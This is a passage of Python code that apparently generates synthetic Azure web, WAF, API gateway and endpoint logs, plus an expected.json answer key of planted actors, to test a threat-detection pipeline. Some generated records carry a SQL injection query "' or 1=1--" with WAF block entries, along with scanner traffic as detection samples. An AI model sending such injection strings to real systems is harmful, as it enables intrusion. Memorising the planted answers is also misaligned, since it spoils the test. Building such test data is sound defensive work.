        es.web(line + 0.0003, VARIANT_JOIN_IPS[0], WWW, "/search", query="q=%27%20or%201%3D1--",
               ua=UA_CHROME, waf=_attack("sqli", "QueryParamValue:q", "' or 1=1--", block=False))
        es.api(line + 0.002, VARIANT_JOIN_IPS[1], "orders", "list-orders", via_afd=False,
               sub="mobile-app", ua=UA_MOBILE_ANDROID)
        es.api(line - 0.01, VARIANT_JOIN_IPS[1], "orders", "list-orders", sub="mobile-app",
               ua=UA_MOBILE_ANDROID)


def _vary_day(es: Estate, pop: Population, vr: random.Random, day: float, d: int) -> float:
    """--vary-days: the day's traffic scale (0.5-2x), a campaign on day 3 only, new entities
    from day 5."""
    if d == 3:
        s_scanner(es, vr, day, ip=VARIANT_CAMPAIGN_IP, name="variant_campaign", hour=14)
    if d == 5:
        pop.clients.extend(Client(vr, pop.pool) for _ in range(40))
    return 0.5 + 1.5 * vr.random()


def generate(out_dir: str | Path, seed: int = 7, days: int = 10, *, vary_days: bool = False,
             long_sessions: bool = False, boundary_joins: bool = False,
             gap_days: Sequence[int] = ()) -> dict[str, Path]:
    """Writes baseline.jsonl and live.jsonl (one Event Hub body per line), baseline_extras.jsonl
    and live_extras.jsonl (the extra sources, kept apart so web-only runs are easy),
    config.json (the allow-lists and pattern config above, as a Config overlay) and
    expected.json ({"seed", "scenarios": [...], "benign": [...], "planted": [every planted
    entity id], "patterns": {group: pattern id}} with the seed's concrete entity ids).
    Returns {"baseline", "live", "baseline_extras", "live_extras", "config", "expected"} paths.
    Same seed → byte-identical files."""
    out = Path(out_dir)
    out.mkdir(parents=True, exist_ok=True)
    rng = random.Random(seed)
    pop = Population(rng)
    live = LIVE_DAY.timestamp()
    day0 = live - days * 86400

    wb = Writer(random.Random(rng.getrandbits(64)))
    eb = Estate(wb, seed)
    variants = vary_days or long_sessions or boundary_joins or bool(gap_days)
    for d in range(days):
        day = day0 + d * 86400
        if not variants:
            ordinary_day(eb, pop, rng, day, d)
            ordinary_extras(wb, rng, day)
            _baseline_actors(eb, rng, day, d)
            pop.next_day(rng)
            continue
        # 0.1.9 (16.4): each variant its own stream per day; a gap day writes nothing
        vr = random.Random(f"{seed}/variant/{d}")
        if d in gap_days:
            pop.next_day(rng)
            continue
        scale = _vary_day(eb, pop, vr, day, d) if vary_days else 1.0
        dr = random.Random(f"{seed}/day/{d}") if vary_days else rng
        ordinary_day(eb, pop, dr, day, d, scale=scale)
        ordinary_extras(wb, dr, day)
        _baseline_actors(eb, dr, day, d)
        if long_sessions:
            _long_sessions(eb, vr, day, d, day0)
        if boundary_joins:
            _boundary_joins(eb, vr, day)
        pop.next_day(rng)
    noise_base = len(pop.noise)

    wl = Writer(random.Random(rng.getrandbits(64)))
    el = Estate(wl, seed)
    el.planted = {k: set(v) for k, v in eb.planted.items()}
    ordinary_day(el, pop, rng, live, days, live=True)
    ordinary_extras(wl, rng, live)
    _plant_live(el, rng, live, days)

    paths = {"baseline": wb.write(out / "baseline.jsonl", duplicate=3),
             "baseline_extras": wb.write(out / "baseline_extras.jsonl", duplicate=1, extras=True),
             "live": wl.write(out / "live.jsonl", duplicate=3),
             "live_extras": wl.write(out / "live_extras.jsonl", duplicate=1, extras=True)}

    scen, benign = expectations(days)
    planted = el.planted

    def entry(e: Expectation) -> dict:
        d = asdict(e)
        d["planted"] = sorted(planted.get(e.name, ()))
        return d

    every = sorted({x for v in planted.values() for x in v})
    groups = {
        "browser": sorted(pop.browsers_live), "mobile": [f"key:{APIM}/mobile-app"],
        "partners": [f"key:{APIM}/partner-initech", "ip:" + PARTNERS["partner-acme"][0],
                     "ip:" + PARTNERS["partner-initech"][0]],
        "googlebot": sorted({"ip:" + r["properties"]["clientIp"] for r in wl.records
                             if r["category"] == "FrontDoorAccessLog"
                             and r["properties"]["userAgent"] == UA_GOOGLEBOT
                             and r["properties"]["clientIp"].startswith("66.249.66.")}),
    }
    groups.update({k: sorted(planted.get(k, ())) for k in GROUP_PATTERNS if k in planted})
    expected = {"seed": seed, "days": days, "live_day": LIVE_DAY.date().isoformat(),
                "scenarios": [entry(e) for e in scen], "benign": [entry(e) for e in benign],
                "planted": every, "patterns": GROUP_PATTERNS, "groups": groups,
                "noise": sorted(set(pop.noise)), "noise_live": sorted(set(pop.noise[noise_base:])),
                "extra_sources": list(EXTRA_SOURCES),
                "counts": {"baseline_records": len(wb.records), "live_records": len(wl.records),
                           "baseline_extras": len(wb.extras), "live_extras": len(wl.extras)}}
    paths["config"] = out / "config.json"
    paths["config"].write_text(json.dumps(config_overlay(), indent=1, sort_keys=True) + "\n")
    paths["expected"] = out / "expected.json"
    paths["expected"].write_text(json.dumps(expected, indent=1, sort_keys=True) + "\n")
    return paths


# ================================================================================ scale mode
def _js(s: str) -> str:
    """A JSON string literal; the common case (printable ASCII without quotes or backslashes)
    skips json.dumps."""
    if s.isascii() and s.isprintable() and '"' not in s and "\\" not in s:
        return '"' + s + '"'
    return json.dumps(s)


_jc = lru_cache(maxsize=65_536)(_js)     # for values that repeat: hosts, UAs, methods, paths
_J_AFD_HEAD = ('"resourceId":' + _js(AFD_RID) + ',"category":"FrontDoorAccessLog",'
               '"operationName":"Microsoft.Cdn/Profiles/AccessLog/Write","properties":{')
_J_ITEMS, _J_PAGE = json.dumps('{"items":[]}'), json.dumps('{"page":1}')
_J_WAF_HEAD = ('"resourceId":' + _js(AFD_RID) + ',"category":"FrontDoorWebApplicationFirewallLog",'
               '"operationName":"Microsoft.Cdn/Profiles/WebApplicationFirewallLog/Write","properties":{')


@lru_cache(maxsize=4096)
def _afd_static(host: str, method: str, http: str, tls: str, cache: str, error: str,
                origin: str | None) -> tuple[str, str]:
    """The AFD fields that depend only on host and settings, as a JSON fragment ending in a
    comma, and the origin host the request was forwarded to ("" if none)."""
    backend, ourl, oip, oname = _origin_fields(host, origin, cache, "/", "")
    return (f'"httpMethod":{_js(method)},"httpVersion":{_js(http)},"securityProtocol":{_js(tls)},'
            f'"routingRuleName":{_js(host.split(".", 1)[0] + "-route")},"rulesEngineMatchNames":[],'
            f'"backendHostname":{_js(backend)},"sentToOriginShield":false,"cacheStatus":{_js(cache)},'
            f'"hostName":{_js(host)},"endpoint":"{AFD_ENDPOINT}","errorInfo":{_js(error)},'
            f'"originIP":{_js(oip)},"originName":{_js(oname)},'), (oname if ourl != "N/A" else "")


@lru_cache(maxsize=65_536)
def _afd_client(ua: str, ip: str, sock: str, ja4: str) -> str:
    return (f'"userAgent":{_js(ua)},"clientIp":{_js(ip)},"socketIp":{_js(sock)}'
            + (',"sslJA4":' + _js(ja4) if ja4 else ""))


def _jn(v) -> str:
    """JSON for an optional scalar (None → null)."""
    return "null" if v is None else (_jc(v) if isinstance(v, str) else json.dumps(v))


class ScaleWriter:
    """Formats records straight to text, one record per line: one f-string template per category
    and shape (AFD, WAF, APIM native, APIM la, App Service), with strings that can carry quotes
    or backslashes (UA, path, query) escaped through a cached json.dumps and the rest already
    JSON-safe. Same signatures as Writer and the same random draws in the same order, so for the
    same RNG state a line parses to exactly the record Writer would have built (tested)."""

    def __init__(self, fp: TextIO, rng: random.Random | None = None) -> None:
        self.fp = fp
        self.rng = rng or random.Random(0)
        self.lines = 0
        self._buf: list[str] = []          # lines are written in batches (flush() or 4096)

    def _out(self, line: str) -> None:
        buf = self._buf
        buf.append(line)
        self.lines += 1
        if len(buf) >= 4096:
            self.flush()

    def flush(self) -> None:
        if self._buf:
            self.fp.write("".join(self._buf))
            self._buf.clear()

    def duplicate(self) -> None:
        """Write the previous line again (Event Hub redelivery)."""
        if self._buf:
            self._out(self._buf[-1])

    def afd(self, ts: float, *, ip: str, host: str, method: str, path: str, query: str = "",
            status: int = 200, ua: str, bytes_out: int, bytes_in: int = 600,
            socket_ip: str | None = None, ja4: str = "", origin: str | None = None,
            cache: str = "CONFIG_NOCACHE", error: str = "NoError", tls: str = "TLS 1.3",
            http: str = "2.0", latency_s: float = 0.05, referer: str = "") -> str:
        # Key order differs from Writer (JSON objects are unordered): the parts that repeat are
        # pre-formatted fragments from two bounded caches, one per (host, method, ...) and one
        # per client, so a line costs a handful of formatted numbers and one escaped URI.
        ref, port, pop = _draw_afd(self.rng)
        static, fwd = _afd_static(host, method, http, tls, cache, error, origin)
        if fwd:
            ourl = _js(_uri(fwd, path, query))
        else:
            ourl = '"N/A"'
        st = str(status)
        rf = ',"referer":' + _js(referer) if referer else ""
        self._out(
            f'{{"time":"{_iso(ts)}",{_J_AFD_HEAD}"trackingReference":"{ref}","clientPort":"{port}",'
            f'"pop":"{pop}","requestUri":{_js(_uri(host, path, query))},"originUrl":{ourl},'
            f'"requestBytes":"{bytes_in}","responseBytes":"{bytes_out}","timeTaken":"{latency_s:.3f}",'
            f'"httpStatusCode":"{st}","httpStatusDetails":"{st}",{static}'
            f'{_afd_client(ua, ip, socket_ip or ip, ja4)}'
            f'{rf}}}}}\n')
        return ref

    def waf(self, ts: float, *, ref: str, ip: str, host: str, path: str, query: str = "",
            rule: str, action: str, mode: str = "prevention", policy: str = "shop-waf",
            matches: Sequence[tuple[str, str]] = (), socket_ip: str | None = None) -> None:
        port = self.rng.randint(1024, 65535)
        m = ",".join(f'{{"matchVariableName":{_js(n[:100])},"matchVariableValue":{_js(v[:100])}}}'
                     for n, v in matches)
        self._out(
            f'{{"time":"{_iso(ts)}",{_J_WAF_HEAD}"clientIP":{_jc(ip)},"clientPort":"{port}",'
            f'"socketIP":{_jc(socket_ip or ip)},"requestUri":{_js(_uri(host, path, query))},'
            f'"ruleName":{_jc(rule)},"policy":{_jc(policy)},"action":{_jc(action)},"host":{_jc(host)},'
            f'"trackingReference":"{ref}","policyMode":{_jc(mode)},'
            f'"details":{{"matches":[{m}],"msg":"","data":""}}}}}}\n')

    def apim(self, ts: float, *, shape: str = "native", service: str = APIM, api: str,
             op: str, method: str, path: str, query: str = "", status: int = 200,
             backend_status: int | None = 200, sub: str = "", user: str = "", ip: str = "",
             xff: str = "", azure_ref: str = "", ua: str, error: str = "", error_source: str = "",
             bytes_out: int = 800, latency_ms: int = 60) -> None:
        url = f"https://{service}.azure-api.net{path}" + (f"?{query}" if query else "")
        burl = f"https://{ORDERS_API}/api{path}" + (f"?{query}" if query else "")
        bms = max(1, latency_ms - 8) if backend_status is not None else 0
        ok = "true" if status < 400 else "false"
        rid = _jc(APIM_RID + service)
        if shape == "la":
            e = error or None
            self._out(
                f'{{"time":"{_iso(ts)}","resourceId":{rid},"category":"GatewayLogs",'
                f'"operationName":"Microsoft.ApiManagement/GatewayLogs","properties":{{'
                f'"ApiId":{_jc(api)},"ApimSubscriptionId":{_jn(sub or None)},"ApiRevision":"1",'
                f'"BackendId":"orders-backend","BackendMethod":{_jc(method)},"BackendProtocol":"HTTP/1.1",'
                f'"BackendRequestBody":null,"BackendRequestHeaders":{{"Accept":"application/json","Host":"{ORDERS_API}"}},'
                f'"BackendResponseBody":{_J_ITEMS if backend_status else "null"},'
                f'"BackendResponseCode":{_jn(backend_status)},"BackendResponseHeaders":{{"Content-Type":"application/json"}},'
                f'"BackendTime":{bms},"BackendUrl":{_js(burl) if backend_status else "null"},'
                f'"Cache":"none","CacheTime":0,"ClientProtocol":"HTTP/1.1","ClientTime":3,"ClientTlsVersion":"1.2",'
                f'"Errors":null,"IsRequestSuccess":{ok},"LastErrorElapsed":{4 if error else "null"},'
                f'"LastErrorMessage":{_jn(f"{error} detected" if error else None)},"LastErrorReason":{_jn(e)},'
                f'"LastErrorScope":{_jn("product" if error else None)},"LastErrorSection":{_jn("inbound" if error else None)},'
                f'"LastErrorSource":{_jn(error_source or None)},"Method":{_jc(method)},"OperationId":{_jc(op)},'
                f'"ProductId":{_jn(PRODUCT.get(sub))},"RequestBody":{_J_PAGE if method != "GET" else "null"},'
                f'"RequestHeaders":{{"Accept":"application/json","User-Agent":{_jc(ua)},"Ocp-Apim-Subscription-Key":"****"}},'
                f'"RequestSize":180,"ResponseBody":"{{\\"ok\\":true}}","ResponseCode":{status},'
                f'"ResponseHeaders":{{"Content-Type":"application/json"}},"ResponseSize":{bytes_out},'
                f'"TotalTime":{latency_ms},"TraceRecords":null,"Url":{_js(url)},"UserId":{_jn(user or None)}}}}}\n')
            return
        corr = _uuid(self.rng)
        hdr = '"User-Agent":' + _jc(ua) + (',"X-Forwarded-For":' + _jc(xff) if xff else "") + \
              (',"X-Azure-Ref":' + _jc(azure_ref) if azure_ref else "")
        if backend_status is not None:
            be = (f',"backendMethod":{_jc(method)},"backendUrl":{_js(burl)},"backendId":"orders-backend",'
                  f'"backendProtocol":"HTTP/1.1","backendResponseCode":{backend_status},"backendTime":{bms}')
        else:
            be = ',"backendResponseCode":0'
        le = (f',"lastError":{{"elapsed":4,"source":{_jc(error_source)},"scope":"product","section":"inbound",'
              f'"reason":{_jc(error)},"message":{_jc(error + " detected")}}}' if error else "")
        self._out(
            f'{{"DeploymentVersion":"0.43.19203.17","Level":{4 if status < 400 else 3},"isRequestSuccess":{ok},'
            f'"time":"{_iso(ts)}","operationName":"Microsoft.ApiManagement/GatewayLogs","category":"GatewayLogs",'
            f'"durationMs":{latency_ms},"callerIpAddress":{_jc(ip)},"correlationId":"{corr}",'
            f'"location":"West Europe","resourceId":{rid},"properties":{{"method":{_jc(method)},"url":{_js(url)},'
            f'"responseCode":{status},"responseSize":{bytes_out},"cache":"none","cacheTime":0,"clientTime":3,'
            f'"requestSize":420,"apiId":{_jc(api)},"operationId":{_jc(op)},"apimSubscriptionId":{_jc(sub)},'
            f'"productId":{_jc(PRODUCT.get(sub, ""))},"userId":{_jc(user)},"apiRevision":"1",'
            f'"clientProtocol":"HTTP/1.1","clientTlsVersion":"1.2","requestHeaders":{{{hdr}}}{be}{le}}}}}\n')

    def app(self, ts: float, *, site: str, host: str, cip: str, method: str, stem: str,
            query: str = "", status: int = 200, sub: str = "0", ua: str, bytes_out: int,
            bytes_in: int = 500, ms: int = 40, user: str = "-", cookie: str | None = None,
            referer: str = "") -> None:
        self._out(
            f'{{"time":"{_iso(ts)}","resourceId":{_jc(APP_RID + site)},"category":"AppServiceHTTPLogs",'
            f'"operationName":"Microsoft.Web/sites/AppServiceHTTPLogs/Write","properties":{{'
            f'"CIp":{_jc(cip)},"ComputerName":{_jc(SITE_COMPUTER.get(site, "RD0003FF000000"))},'
            f'"Cookie":{"null" if cookie is None else _js(cookie)},"CsBytes":{bytes_in},"CsHost":{_jc(host)},'
            f'"CsMethod":{_jc(method)},"CsUriQuery":{_js(query or "-")},"CsUriStem":{_jc(stem)},'
            f'"CsUsername":{_jc(user)},"Referer":{_js(referer or "-")},'
            f'"Result":"{"Success" if status < 400 else "Failure"}","ScBytes":{bytes_out},"ScStatus":{status},'
            f'"ScSubStatus":{_jc(sub)},"ScWin32Status":"0","SPort":"443","TimeTaken":{ms},"UserAgent":{_jc(ua)}}}}}\n')


# ------------------------------------------------------------------ scale-mode population
DIURNAL = (3, 2, 2, 2, 2, 3, 5, 7, 9, 10, 10, 10, 10, 10, 10, 10, 10, 9, 9, 8, 7, 6, 5, 4)


@lru_cache(maxsize=8)
def _zipf_cum(n: int, s: float = 1.1) -> list[float]:
    return list(accumulate(1 / (k ** s) for k in range(1, n + 1)))


def _zipf(rng: random.Random, n: int) -> int:
    cum = _zipf_cum(n)
    return bisect_left(cum, rng.random() * cum[-1])


@lru_cache(maxsize=262_144)
def _day_client(seed: int, d: int, slot: int, per_day: int) -> tuple[str, str, str]:
    return _scale_client(seed, _client_gid(seed, d, slot, per_day))


@lru_cache(maxsize=262_144)
def _scale_client(seed: int, gid: int) -> tuple[str, str, str]:
    """(ip, ua, ja4) of a scale-mode client, from a hash of its global id (no shared state, so
    every file can derive any client)."""
    h = hashlib.blake2b(f"{seed}|c|{gid}".encode(), digest_size=8).digest()
    ip = f"{RESIDENTIAL_OCTETS[h[0] % len(RESIDENTIAL_OCTETS)]}.{h[1]}.{h[2]}.{2 + h[3] % 252}"
    ua, ja4, _ = BROWSERS[h[4] % len(BROWSERS)]
    return ip, ua, ja4


def _client_gid(seed: int, d: int, slot: int, per_day: int) -> int:
    """Slot `slot` of day `d`: 20% of slots are yesterday's client again, the rest are new."""
    while d > 0 and (slot * 2654435761 + d * 97 + seed) % 5 == 0:
        d -= 1
    return d * per_day + slot


@dataclass(frozen=True)
class _ScaleTask:
    path: str
    seed: int
    d: int
    day: float
    hours: tuple[int, ...]
    part: int
    parts: int
    n: int                       # records to write (approximately; whole events)
    clients: int
    products: int
    gzip: bool
    planted: tuple[str, ...]     # pre-serialised planted lines for this file


def _open_out(path: str, gz: bool) -> TextIO:
    if gz:  # no file name and mtime 0 in the header: identical bytes on every run
        raw = gzip.GzipFile(filename="", mode="wb", compresslevel=6, mtime=0,
                            fileobj=open(path, "wb"))
        return io.TextIOWrapper(raw, encoding="utf-8", newline="\n")
    return open(path, "w", encoding="utf-8", newline="\n")


def _scale_file(task: _ScaleTask) -> tuple[str, int]:
    """Writes one hourly (or part) file. Its RNG is seeded from (seed, day, first hour, part)."""
    rng = random.Random(f"{task.seed}|{task.d}|{task.hours[0]}|{task.part}")
    with _open_out(task.path, task.gzip) as fp:
        sw = ScaleWriter(fp, rng)
        wsum = sum(DIURNAL[h] for h in task.hours)
        for h in task.hours:
            target = sw.lines + task.n * DIURNAL[h] / wsum
            start = task.day + h * 3600 + task.part * (3600 / task.parts)
            end = start + 3600 / task.parts
            rate = max(1.0, (target - sw.lines) / 1.33) / (end - start)
            t = start
            while sw.lines < target:
                t = min(t + rng.expovariate(rate), end - 0.001)
                _scale_event(sw, rng, t, task)
                if rng.random() < 0.01:
                    sw.duplicate()
        for line in task.planted:
            sw._out(line)
        sw.flush()
        return task.path, sw.lines


_SCALE_KINDS = (("static", 32), ("page", 15), ("api_afd", 6), ("api_la", 12), ("api_direct", 6),
                ("hostile", 2), ("probe", 2))
_SCALE_CUM = list(accumulate(w for _, w in _SCALE_KINDS))


def _scale_event(sw: ScaleWriter, rng: random.Random, t: float, task: _ScaleTask) -> None:
    """One request of the mix of section 18.5 (AFD ~55%, WAF ~4%, APIM ~24%, App ~17%)."""
    rnd = rng.random
    r = rnd()
    kind = _SCALE_KINDS[bisect_left(_SCALE_CUM, r * _SCALE_CUM[-1])][0]
    if kind in ("static", "page"):
        ip, ua, ja4 = _day_client(task.seed, task.d, _zipf(rng, task.clients), task.clients)
        r = rnd()
        if kind == "static":
            sw.afd(t, ip=ip, host=WWW, method="GET", path=STATIC[int(r * 6)], ua=ua,
                   ja4=ja4, bytes_out=2_000 + int(r * 1_000_003) % 118_000, cache="HIT", latency_s=0.004)
        else:
            pid = 1000 + _zipf(rng, task.products)
            path = "/products/" + str(pid) if r < 0.6 else "/category/" + CATEGORIES[pid % 8]
            lat = 0.03 + 0.22 * rnd()
            size = 18_000 + int(r * 1_000_003) % 72_000
            sw.afd(t, ip=ip, host=WWW, method="GET", path=path, ua=ua, ja4=ja4, bytes_out=size, latency_s=lat)
            sw.app(t - lat / 2, site="shop-web", host=SHOP_WEB, cip=_afd_ip(rng), method="GET", stem=path,
                   ua=ua, bytes_out=size, ms=max(1, int(lat * 800)))
    elif kind == "api_afd":
        ip = _day_client(task.seed, task.d, _zipf(rng, task.clients), task.clients)[0]
        oid = 10_000 + _zipf(rng, task.products * 20)
        ua = UA_MOBILE_IOS if oid % 2 else UA_MOBILE_ANDROID
        path = f"/orders/{oid}"
        ref = sw.afd(t + 0.05, ip=ip, host=API, method="GET", path=path, ua=ua, bytes_out=3_000, latency_s=0.05)
        sw.apim(t, api="orders", op="get-order", method="GET", path=path, sub="mobile-app",
                ip=_afd_ip(rng), xff=ip, azure_ref=ref, ua=ua, bytes_out=3_000, latency_ms=50)
    elif kind == "api_la":
        k = rng.randrange(max(2, task.clients // 4000))
        sw.apim(t, shape="la", api="catalog", op="get-item", method="GET",
                path=f"/catalog/items/{1000 + _zipf(rng, task.products)}", sub=f"internal-reporting-{k}",
                ua="ReportingService/3.2", bytes_out=rng.randint(800, 4_000), latency_ms=rng.randint(20, 120))
    elif kind == "api_direct":
        k = rng.randrange(max(3, task.clients // 2000))
        sw.apim(t, api="orders", op="list-orders", method="GET", path="/orders", query="since=-5m",
                sub=f"partner-{k:04d}", ip=f"198.51.{100 + k // 250 % 4}.{1 + k % 250}",
                ua=f"PartnerSync{k}/1.0", bytes_out=rng.randint(3_000, 6_000), latency_ms=rng.randint(30, 150))
    elif kind == "hostile":
        h = rng.getrandbits(24)
        ip = f"{NOISE_OCTETS[h % len(NOISE_OCTETS)]}.{(h >> 8) & 255}.{h >> 16}.{2 + h % 250}"
        ref = sw.afd(t, ip=ip, host=WWW, method="GET", path="/search", query="q=%27%20or%201%3D1--",
                     status=403, ua=UA_GO, bytes_out=380, origin="", cache="N/A", latency_s=0.004)
        for rule in RULES["sqli"]:
            sw.waf(t - 0.0005, ref=ref, ip=ip, host=WWW, path="/search", query="q=%27%20or%201%3D1--",
                   rule=rule, action="AnomalyScoring", matches=(("QueryParamValue:q", "' or 1=1--"),))
        sw.waf(t - 0.0005, ref=ref, ip=ip, host=WWW, path="/search", query="q=%27%20or%201%3D1--",
               rule=BLOCKING, action="Block")
    else:
        site = ("shop-web", "legacy-reports", "orders-api")[rng.randrange(3)]
        sw.app(t, site=site, host=SITE_HOST[site], cip=_afd_ip(rng), method="HEAD", stem="/", ua=UA_PROBE,
               bytes_out=0, ms=3)


def _scale_extras(args: tuple) -> tuple[str, int]:
    """One day of extra-source records (~0.5% of the web volume), streamed in hourly batches."""
    path, seed, d, day, n, gz = args
    rng = random.Random(f"{seed}|{d}|x")
    w = Writer(rng)
    count = 0
    with _open_out(path, gz) as fp:
        for h in range(24):
            for _ in range(max(1, int(n * DIURNAL[h] / sum(DIURNAL)))):
                t = day + h * 3600 + rng.uniform(0, 3600)
                r = rng.random()
                if r < 0.6:
                    w.kv(t, vault=VAULT, op="SecretGet", ip=f"{AZURE_MI_NET}.{rng.randint(4, 9)}", oid=MI_OID,
                         appid=MI_APPID, name=f"secret-{rng.randrange(40)}")
                elif r < 0.8:
                    w.graph(t, ip=f"{AZURE_MI_NET}.20", app=REPORTING_APP[1], method="GET",
                            uri=rng.choice(("/users", "/groups")), ua="ReportingSync/1.4")
                elif r < 0.95:
                    w.signin(t, ip=f"82.{rng.randrange(256)}.{rng.randrange(256)}.9",
                             upn=f"user{rng.randrange(5000)}@contoso-shop.test", app="OfficeHome",
                             result=0 if rng.random() < 0.95 else 50126, ua=UA_EDGE)
                else:
                    w.mde_proc(t, device=f"web-iis{rng.randint(1, 8):02d}", parent="w3wp.exe", child="csc.exe",
                               grandparent="svchost.exe", cmd='"csc.exe" /noconfig /fullpaths @"x.cmdline"')
            w.extras.sort(key=lambda r: r["time"])
            for rec in w.extras:
                fp.write(json.dumps(rec, separators=(",", ":")))
                fp.write("\n")
            count += len(w.extras)
            w.extras.clear()
    return path, count


def _file_plan(files: int) -> list[tuple[tuple[int, ...], int, int]]:
    """(hours, part, parts per hour) of each file of a day: files=0 → one per hour; files=N <= 24
    → N files of consecutive hours; files=N > 24 → ceil(N/24) parts per hour."""
    if files <= 0:
        return [((h,), 0, 1) for h in range(24)]
    if files <= 24:
        return [(tuple(h for h in range(24) if h * files // 24 == k), 0, 1) for k in range(files)]
    parts = math.ceil(files / 24)
    return [((h,), p, parts) for h in range(24) for p in range(parts)]


def generate_scale(out_dir: str | Path, *, records: int = 5_000_000, days: int = 2, seed: int = 7,
                   files: int = 0, gzip: bool = False, workers: int = 1,
                   plant: bool = True) -> dict[str, Path]:
    """baseline/ (all days but the last) and live/ (the last day) of hourly files
    web-YYYYMMDDTHH-p00.jsonl (files=0: one per hour; files=N: N parts per day), plus
    config.json and expected.json. Each file is generated by its own random.Random seeded from
    (seed, day, hour, part), so files can be written by `workers` processes in any order and the
    output is identical for any `workers`."""
    out = Path(out_dir)
    days = max(1, days)
    for sub in ("baseline", "live"):
        (out / sub).mkdir(parents=True, exist_ok=True)
    live = LIVE_DAY.timestamp()
    day0 = live - (days - 1) * 86400
    per_day = max(1, records // days)
    clients = max(100, per_day // 40)
    products = max(400, per_day // 2000)
    plan = _file_plan(files)
    ext = ".jsonl.gz" if gzip else ".jsonl"

    # Planted actors come from the small estate's scenario code, written by one Writer in the
    # parent and handed to the file whose hour they fall in (appended after its ordinary lines).
    planted_lines: dict[tuple[int, int, int], list[str]] = {}
    planted_extras: dict[int, list[str]] = {}
    es = Estate(Writer(random.Random(f"{seed}|plant")))
    if plant:
        prng = random.Random(f"{seed}|plant-actors")
        base_days = days - 1
        for d in range(base_days):
            _baseline_actors(es, prng, day0 + d * 86400, d + 10 - base_days if base_days < 10 else d)
        _plant_live(es, prng, live, days - 1 if days - 1 >= 10 else 10)
        for rec in sorted(es.w.records, key=lambda r: r["time"]):
            ts = _parse_iso(rec["time"])
            d = int((ts - day0) // 86400)
            if not 0 <= d < days:
                continue
            h = int((ts - day0 - d * 86400) // 3600)
            k = next(i for i, (hours, p, parts) in enumerate(plan)
                     if h in hours and (parts == 1 or p == int((ts % 3600) // (3600 / parts))))
            planted_lines.setdefault((d, k, 0), []).append(json.dumps(rec, separators=(",", ":")) + "\n")
        for rec in sorted(es.w.extras, key=lambda r: r["time"]):
            d = int((_parse_iso(rec["time"]) - day0) // 86400)
            if 0 <= d < days:
                planted_extras.setdefault(d, []).append(json.dumps(rec, separators=(",", ":")) + "\n")

    tasks, xtasks = [], []
    for d in range(days):
        day = day0 + d * 86400
        sub = "live" if d == days - 1 else "baseline"
        stamp = time.strftime("%Y%m%d", time.gmtime(day))
        for k, (hours, part, parts) in enumerate(plan):
            n = round(per_day * sum(DIURNAL[h] for h in hours) / sum(DIURNAL) / parts)
            path = out / sub / f"web-{stamp}T{hours[0]:02d}-p{part:02d}{ext}"
            tasks.append(_ScaleTask(str(path), seed, d, day, hours, part, parts, n, clients, products,
                                    gzip, tuple(planted_lines.get((d, k, 0), ()))))
        xtasks.append((str(out / sub / f"x-{stamp}{ext}"), seed, d, day, max(24, per_day // 200), gzip))

    if workers > 1:
        from concurrent.futures import ProcessPoolExecutor
        with ProcessPoolExecutor(max_workers=workers) as pool:
            list(pool.map(_scale_file, tasks, chunksize=1))
            list(pool.map(_scale_extras, xtasks))
    else:
        for task in tasks:
            _scale_file(task)
        for xt in xtasks:
            _scale_extras(xt)
    # planted extra-source records go to their own file per day, so x-*.jsonl stays generated
    for d, lines in sorted(planted_extras.items()):
        sub = "live" if d == days - 1 else "baseline"
        stamp = time.strftime("%Y%m%d", time.gmtime(day0 + d * 86400))
        with _open_out(str(out / sub / f"x-{stamp}-planted{ext}"), gzip) as fp:
            fp.writelines(lines)

    scen, benign = expectations(max(10, days - 1))
    expected = {"seed": seed, "days": days, "records": records, "scale": True,
                "live_day": LIVE_DAY.date().isoformat(), "planted_scenarios": plant,
                "scenarios": [dict(asdict(e), planted=sorted(es.planted.get(e.name, ()))) for e in scen] if plant else [],
                "benign": [dict(asdict(e), planted=sorted(es.planted.get(e.name, ()))) for e in benign] if plant else [],
                "planted": sorted({x for v in es.planted.values() for x in v}),
                "patterns": GROUP_PATTERNS}
    (out / "config.json").write_text(json.dumps(config_overlay(), indent=1, sort_keys=True) + "\n")
    (out / "expected.json").write_text(json.dumps(expected, indent=1, sort_keys=True) + "\n")
    return {"baseline": out / "baseline", "live": out / "live", "config": out / "config.json",
            "expected": out / "expected.json"}
